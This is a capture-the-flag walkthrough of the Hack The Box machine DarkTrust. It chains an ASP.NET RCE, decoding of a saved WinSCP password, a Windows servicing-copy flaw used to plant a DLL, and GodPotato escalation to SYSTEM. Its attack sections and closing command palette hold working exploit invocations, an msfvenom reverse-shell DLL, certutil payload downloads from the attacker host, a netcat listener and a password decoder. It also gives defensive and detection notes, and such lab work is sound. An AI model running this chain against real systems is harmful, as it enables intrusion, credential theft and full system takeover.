<div align="center">

<img src="https://capsule-render.vercel.app/api?type=waving&height=220&color=0:0b1220,45:172554,100:0ea5e9&text=HTB%20DarkTrust&fontColor=ffffff&fontSize=58&fontAlignY=36&desc=Trust%20nothing.%20Verify%20everything.&descAlignY=60&animation=fadeIn" width="100%" />

![Platform](https://img.shields.io/badge/Platform-Hack%20The%20Box-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)
![OS](https://img.shields.io/badge/OS-Windows%20Server%202025-0078D6?style=for-the-badge&logo=windows&logoColor=white)
![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange?style=for-the-badge)
![Chain](https://img.shields.io/badge/Chain-NemesIIS%20%7C%20WinSCP%20%7C%20TrustFall%20%7C%20GodPotato-7C3AED?style=for-the-badge)

### *A story about trusting the wrong file, the wrong password, and the wrong DLL.*

</div>

---

> [!IMPORTANT]
> **GitHub-safe writeup.** DarkTrust was an active HTB machine when this walkthrough was produced. Flags are redacted. Lab credentials are included only to document the path; placeholders such as `<VPN_IP>` should be replaced with your own values.

> [!WARNING]
> This is for authorized Hack The Box lab use only. Do not run these steps against systems you do not own or have explicit permission to test.

---

## TL;DR

DarkTrust is a Windows Server 2025 box built from a chain of broken trust assumptions:

1. A cookieless ASP.NET request reaches a WinSxS page and injects VB.NET into the page class, giving code execution as the IIS app-pool identity `svc_web`. (**CVE-2026-142748, NemesIIS**)
2. A saved `WinSCP.ini` contains `UseMasterPassword=0` and a reversible password for `sarah`. The password unlocks RDP.
3. From `sarah`'s interactive desktop, a CBS COM authorization flaw copies a malicious `tzres.dll` into `C:\Windows\System32\wbem`. (**CVE-2026-88235, TrustFall**)
4. Running `systeminfo` makes `wmiprvse.exe` load `tzres.dll`; the listener receives a shell as `NT AUTHORITY\NETWORK SERVICE` with `SeImpersonatePrivilege`.
5. GodPotato turns that impersonation privilege into `NT AUTHORITY\SYSTEM`.

```text
[443] NemesIIS
  |
  v
[svc_web] -- WinSCP.ini --> [sarah] -- RDP --> [TrustFall]
                                                 |
                                                 v
[SYSTEM] <-- GodPotato <-- [NETWORK SERVICE] <-- tzres.dll
```

---

## Engagement Snapshot

| Field | Value |
|---|---|
| Machine | DarkTrust |
| Platform | Hack The Box |
| OS | Windows Server 2025 Datacenter |
| Difficulty | Medium |
| Creator | 0xEr3bus |
| Released | 2026-12-10 |
| Target | `10.129.151.168` |
| Open ports | `443/tcp` HTTPS, `3389/tcp` RDP |
| Web stack | Microsoft IIS 10.0, ASP.NET 4.0.30319 |
| Initial access | CVE-2026-142748 (NemesIIS) |
| Privilege escalation | CVE-2026-88235 (TrustFall) + GodPotato |
| Final context | `NT AUTHORITY\SYSTEM` |
| Flags | user: `<redacted>`, root: `<redacted>` |

### Table of Contents

1. [Recon: Two Doors](#recon-two-doors)
2. [Act I: NemesIIS and the Cookieless Injection](#act-i-nemesiis-and-the-cookieless-injection)
3. [Act II: The WinSCP Diary](#act-ii-the-winscp-diary)
4. [Act III: TrustFall When SYSTEM Copies the Bait](#act-iii-trustfall-when-system-copies-the-bait)
5. [Act IV: The Potato at the End of the World](#act-iv-the-potato-at-the-end-of-the-world)
6. [Attack Graph](#attack-graph)
7. [Cast of Characters](#cast-of-characters)
8. [Defensive Notes](#defensive-notes)
9. [Command Palette](#command-palette)
10. [Final Thoughts](#final-thoughts)

---

## Recon: Two Doors

A quick scan exposes a very small attack surface. There is no SMB, no WinRM, and no HTTP on port 80. What remains is a certificate-backed web application and RDP.

```bash
nmap -sC -sV -Pn -p 443,3389 10.129.151.168
```

```text
PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/https?
| ssl-cert: Subject: commonName=DarkTrust
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: DARKTRUST
|   Product_Version: 10.0.26100
```

The web scanner named the application **DarkTrust Advisory** and recognised the stack:

```text
https://10.129.151.168 [200 OK]
  Title: DarkTrust Advisory
  Server: Microsoft-IIS/10.0
  Technologies: IIS:10.0, Microsoft ASP.NET:4.0.30319, Windows Server
```

A current Windows Server 2025 build (`10.0.26100`) with .NET Framework in the picture is a strong hint to check recent ASP.NET security advisories. One name in particular stands out: **NemesIIS**.

---

## Act I: NemesIIS and the Cookieless Injection

**CVE-2026-142748** is an unauthenticated remote code execution vulnerability in ASP.NET Framework on IIS. The public write-ups describe it as a chain of small parser confusions:

- a cookieless session token,
- a smuggled colon,
- a legacy `...` traversal to a page inside `WinSxS`,
- ASP.NET compiling that page as VB.NET,
- and curly quotes plus U+2028 breaking out of the generated `#ExternalSource` line.

The result is attacker-controlled VB.NET inside a page class. The proof-of-concept injects a field initializer, so the code runs as soon as the page class is used. The HTB-lab variant goes one step further: it downloads a tiny .NET assembly in memory, invokes its entry point, and threads a `cmd.exe` shell back to the attacker. No PowerShell process, no script file on disk.

### Step 1: Confirm the reachability marker

The generic PoC proves the vulnerable request path before attempting a shell:

```bash
git clone https://github.com/dinosn/CVE-2026-142748.git
python3 -I CVE-2026-142748/poc.py \
  --target https://10.129.151.168 \
  --insecure \
  --verbose
```

Successful response:

```text
NEMESIIS-RCE:DARKTRUST
X-NemesIIS: 59dd3d24
HTTP 200 OK
```

That is enough to confirm the target is running the vulnerable code path.

### Step 2: Ask for a shell

The lab variant lives in a separate repository and adds a callback server, an in-memory second stage, and a shell listener:

```bash
git clone https://github.com/dinosn/CVE-2026-142748-htb-lab.git
cd CVE-2026-142748-htb-lab

python3 -I poc.py \
  --target https://10.129.151.168 \
  --callback <VPN_IP>:8000 \
  --shell <VPN_IP>:4444 \
  --insecure \
  --run 'hostname && whoami && type C:\Users\svc_web\Desktop\user.txt && type "C:\Program Files\WinSCP\WinSCP.ini" && whoami /priv'
```

The shell arrives inside `w3wp.exe`:

```text
DarkTrust
darktrust\svc_web
<USER_FLAG_REDACTED>
```

The `whoami /priv` output is deliberately boring: `SeChangeNotifyPrivilege` and `SeIncreaseWorkingSetPrivilege` only. There is no `SeImpersonatePrivilege` on this account, so the path to SYSTEM is not in the token. It is in the files.

The same command dumps an interesting local file:

```ini
[Configuration]
JumpList=sarah@dc.darktrust.htb

[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53
UseMasterPassword=0
```

A saved session, a username, and a reversible password. The box practically writes the next chapter for you.

---

## Act II: The WinSCP Diary

WinSCP can encrypt saved passwords with a master password. Here `UseMasterPassword=0` means there is no master password, so the stored value is obfuscated rather than protected. The format is a stream of hex-encoded characters, and the decoder derives a small prefix key from the session's username and hostname.

The character transform is compact: take two hex digits, combine the first nibble with the second byte, XOR with `0xA3`, and invert:

```python
def decode_char(blob):
    hi = int(blob[0], 16) << 4
    lo = int(blob[1], 16)
    return (~((hi + lo) ^ 0xA3)) & 0xFF, blob[2:]


def decode_winscp(blob, key):
    flag, blob = decode_char(blob)
    if flag == 0xFF:
        _, blob = decode_char(blob)
        length, blob = decode_char(blob)
    else:
        length = flag

    skip, blob = decode_char(blob)
    blob = blob[skip * 2:]

    out = ""
    for _ in range(length):
        ch, blob = decode_char(blob)
        out += chr(ch)

    return out[len(key):] if flag == 0xFF else out


enc = "A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53"
print(decode_winscp(enc, "sarahdc.darktrust.htb"))
# eHZGymcLkQnN7!
```

The recovered password is `eHZGymcLkQnN7!`. The username in the saved session is `sarah`, and the box is listening on RDP. Time to trade a command shell for a desktop.

```bash
xfreerdp /v:10.129.151.168 /u:sarah /d:DARKTRUST '/p:eHZGymcLkQnN7!' \
  /cert:ignore /sec:tls /size:1280x800 +auto-reconnect
```

On first logon, Windows Server 2025 shows the diagnostic-data choice. Selecting option `1` (Required) moves things along. Server Core's `SConfig` menu appears next; option `15` exits to PowerShell as `sarah`:

```text
PS C:\Users\sarah>
```

An interactive desktop as a normal user is the missing piece for the next bug: TrustFall needs an INTERACTIVE logon token.

---

## Act III: TrustFall When SYSTEM Copies the Bait

**CVE-2026-88235 (TrustFall)** is an authorization flaw in the Windows Component-Based Servicing (CBS) COM surface. The `Component Based Servicing Session` object is exposed to `INTERACTIVE` users and is hosted by `TrustedInstaller.exe`. A normal logged-in user can call `CreateExternalTransformerExecutor` and obtain a servicing executor. The executor's `CopyData` plugin trusts the caller's manifest and copies a caller-selected file to a caller-selected destination inside `TiWorker.exe`, which runs as LocalSystem.

In other words: any interactive user gets a SYSTEM-owned file-copy primitive. DarkTrust provides a perfect destination. `systeminfo` asks WMI for information, and `wmiprvse.exe` loads `tzres.dll` from `C:\Windows\System32\wbem`. That directory is normally off-limits. TrustFall turns it into a drop zone.

### Step 1: Build the two pieces

Compile the TrustFall client and generate a reverse-shell DLL:

```bash
git clone https://github.com/crisprss/CVE-2026-88235.git
cd CVE-2026-88235/src

x86_64-w64-mingw32-gcc -O2 -o poc.exe poc.c -lole32 -luuid -municode

msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=<VPN_IP> LPORT=9001 \
  -f dll -o tzres.dll
```

Also stage `gp.exe` (GodPotato, .NET 4 build). Then serve the three files and wait for the shell:

```bash
python3 -m http.server 8000 --bind 0.0.0.0
# in another terminal
nc -lvnp 9001
```

### Step 2: Pull the payloads into sarah's session

In sarah's PowerShell, use `certutil` as a simple HTTP client:

```powershell
cd C:\Users\Public

certutil -urlcache -split -f http://<VPN_IP>:8000/poc.exe C:\Users\Public\poc.exe
certutil -urlcache -split -f http://<VPN_IP>:8000/tzres.dll C:\Users\Public\tzres.dll
certutil -urlcache -split -f http://<VPN_IP>:8000/gp.exe C:\Users\Public\gp.exe
```

### Step 3: Ask TrustedInstaller to move the DLL

```powershell
C:\Users\Public\poc.exe copy --src C:\Users\Public\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
```

The important lines:

```text
operation: copy
type: File
src: C:\Users\Public\tzres.dll
dst: C:\Windows\System32\wbem
name: tzres.dll
...
CoCreateInstance(ICbsSession9)
CreateExternalTransformerExecutor
Executor::Initialize
Executor::Install
Executor::Commit
[*] COPY DATA SUCCESS
target-exists: yes
```

A normal user just wrote a file into `System32\wbem` as SYSTEM.

### Step 4: Trigger the load

```powershell
systeminfo | Out-Null
```

> [!TIP]
> PowerShell trap: `systeminfo > nul` does not behave like it does in `cmd.exe`. PowerShell's `Out-File` tries to open `nul` as a device and throws "FileStream was asked to open a device that was not a file". Use `systeminfo | Out-Null`, `> $null`, or run the trigger from `cmd.exe`.

The WMI provider host loads the planted language-resource DLL. The listener catches:

```text
connect to [<VPN_IP>] from (UNKNOWN) [10.129.151.168] 62757
Microsoft Windows [Version 10.0.26100.xxxx]
C:\Windows\System32> whoami
nt authority\network service
```

Privileges confirm the next move:

```text
C:\Windows\System32> whoami /priv

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

The DLL does not run as `sarah`; it runs as the WMI provider host's identity, `NT AUTHORITY\NETWORK SERVICE`. That account still has `SeImpersonatePrivilege`. Game on.

---

## Act IV: The Potato at the End of the World

`SeImpersonatePrivilege` lets a process impersonate a client after authentication. The GodPotato family abuses that ability to coerce a token from a privileged Windows service and steal a SYSTEM token. No memory corruption, no kernel driver; just the sort of "feature" that makes Windows privilege escalation feel like a card trick.

Execute `gp.exe` as `NETWORK SERVICE` and ask it to run a command as SYSTEM:

```cmd
C:\Users\Public\gp.exe -cmd "cmd /c copy C:\Users\Administrator\Desktop\root.txt C:\Users\Public\r.txt"
```

The log shows the transformation:

```text
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 424 Token:0x748  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 4964
        1 file(s) copied.
```

Read the prize:

```cmd
C:\Windows\System32>type C:\Users\Public\r.txt
<ROOT_FLAG_REDACTED>
```

Both flags are captured and submitted. The box falls with a quiet little `1 file(s) copied.` rather than an explosion.

---

## Attack Graph

```mermaid
flowchart TD
    A["443/tcp: IIS 10.0 / ASP.NET 4.0.30319"] --> B["CVE-2026-142748 (NemesIIS)"]
    B -->|"cookieless VB.NET injection"| C["cmd.exe as svc_web"]
    C --> D["user.txt + WinSCP.ini"]
    D -->|"reversible password, UseMasterPassword=0"| E["sarah credentials"]
    E --> F["RDP 3389: Windows Server 2025"]
    F --> G["CVE-2026-88235 (TrustFall): ICbsSession9 CopyData"]
    G --> H["C:/Windows/System32/wbem/tzres.dll"]
    H --> I["systeminfo -> wmiprvse loads tzres.dll"]
    I --> J["NT AUTHORITY NETWORK SERVICE + SeImpersonatePrivilege"]
    J --> K["GodPotato -> NT AUTHORITY SYSTEM"]
    K --> L["root.txt"]
```

---

## Cast of Characters

| Character | Where it lives | Role in the story |
|---|---|---|
| `w3wp.exe` / `svc_web` | IIS application pool | First victim; executes the injected VB.NET and leaks files |
| `WinSCP.ini` | `C:\Program Files\WinSCP\` | Convenient diary entry with a reversible password |
| `sarah` | Local user, RDP | Interactive user whose token satisfies TrustFall's `INTERACTIVE` requirement |
| `TrustedInstaller.exe` / `TiWorker.exe` | CBS servicing | Copies `tzres.dll` to `System32\wbem` as LocalSystem |
| `wmiprvse.exe` | WMI provider host | Loads the planted `tzres.dll` during `systeminfo` |
| `NETWORK SERVICE` | WMI provider host identity | Has `SeImpersonatePrivilege`, the raw material for GodPotato |
| GodPotato | `C:\Users\Public\gp.exe` | Turns impersonation privilege into a SYSTEM token |
| `Administrator` | `C:\Users\Administrator\Desktop\` | Holds the final flag |

---

## Defensive Notes

- **Patch first.** Apply the .NET Framework cumulative updates that fix CVE-2026-142748 and the Windows servicing update for CVE-2026-88235. The rest of this list is damage control, not a substitute for patching.
- **Disable cookieless sessions if you do not need them.** Cookieless session tokens expand the URL parsing surface. Pair that with strict URL normalization and a WAF rule that treats traversal and Unicode line separators in paths as suspicious.
- **Never store credentials with `UseMasterPassword=0`.** Use WinSCP's master password or an external credential broker. Restrict who can read `WinSCP.ini`, and rotate saved credentials immediately if the file is exposed.
- **Treat RDP as a privilege boundary.** Require MFA, restrict source addresses, and avoid granting interactive logon to service-adjacent accounts. TrustFall needed `sarah` to be interactive; remove that requirement from the attacker's path.
- **Watch `C:\Windows\System32\wbem` for changes.** Unexpected writes to `tzres.dll` or other WMI provider binaries are high signal. Alert on non-SYSTEM processes causing them, and on CBS COM activity from ordinary interactive users.
- **Do not hand out `SeImpersonatePrivilege` casually.** It is common on service accounts and it is a direct route through the potato family. Review service-account token privileges and remove it where the workload does not require it.
- **Detection ideas:**
  - Sysmon Event ID 1: `certutil.exe` downloading executables, `gp.exe`, `cmd.exe /c copy ...root.txt`.
  - Sysmon Event ID 7: `tzres.dll` loaded by `wmiprvse.exe` from `System32\wbem`.
  - Sysmon Event ID 11: new file in `C:\Windows\System32\wbem`.
  - Sysmon Event ID 3: unusual outbound connections from `wmiprvse.exe` or `w3wp.exe`.
  - Defender: monitor for the msfvenom DLL and for unsigned .NET executables dropped under `C:\Users\Public`.

---

## Command Palette

A compact copy of the path, without the story. Replace `<VPN_IP>` and redacted values with your own.

```bash
# Recon
nmap -sC -sV -Pn -p 443,3389 10.129.151.168

# NemesIIS: marker then shell
python3 -I CVE-2026-142748/poc.py --target https://10.129.151.168 --insecure --verbose
python3 -I CVE-2026-142748-htb-lab/poc.py \
  --target https://10.129.151.168 --callback <VPN_IP>:8000 --shell <VPN_IP>:4444 \
  --insecure --run 'hostname && whoami && type C:\Users\svc_web\Desktop\user.txt && type "C:\Program Files\WinSCP\WinSCP.ini" && whoami /priv'

# Decode WinSCP password
python3 winscp_decode.py   # key = username + hostname -> sarahdc.darktrust.htb

# RDP as sarah
xfreerdp /v:10.129.151.168 /u:sarah /d:DARKTRUST '/p:<DECODED_PASSWORD>' /cert:ignore /sec:tls /size:1280x800 +auto-reconnect

# TrustFall build and stage
x86_64-w64-mingw32-gcc -O2 -o poc.exe poc.c -lole32 -luuid -municode
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<VPN_IP> LPORT=9001 -f dll -o tzres.dll
python3 -m http.server 8000 --bind 0.0.0.0
nc -lvnp 9001
```

```powershell
# sarah's PowerShell
cd C:\Users\Public
certutil -urlcache -split -f http://<VPN_IP>:8000/poc.exe C:\Users\Public\poc.exe
certutil -urlcache -split -f http://<VPN_IP>:8000/tzres.dll C:\Users\Public\tzres.dll
certutil -urlcache -split -f http://<VPN_IP>:8000/gp.exe C:\Users\Public\gp.exe
C:\Users\Public\poc.exe copy --src C:\Users\Public\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
systeminfo | Out-Null

# NETWORK SERVICE shell
C:\Users\Public\gp.exe -cmd "cmd /c copy C:\Users\Administrator\Desktop\root.txt C:\Users\Public\r.txt"
type C:\Users\Public\r.txt
```

---

## Final Thoughts

DarkTrust is a box about the cost of trusting the wrong thing at every layer:

- IIS trusted the URL parser.
- WinSCP trusted an encrypted file without a master password.
- TrustedInstaller trusted a COM caller to behave.
- WMI trusted a DLL in its search path.
- Windows handed a service account a token privilege it did not need.

Every step is small. Put them together and an unauthenticated HTTP request becomes `NT AUTHORITY\SYSTEM`. The fix is not one magic control; it is the boring discipline of verifying callers, paths, files, and credentials at each boundary.

Trust is not a security control. Verification is.

---

*Walkthrough produced for the Hack The Box DarkTrust machine. Flags redacted; lab credentials shown only for educational reconstruction.*
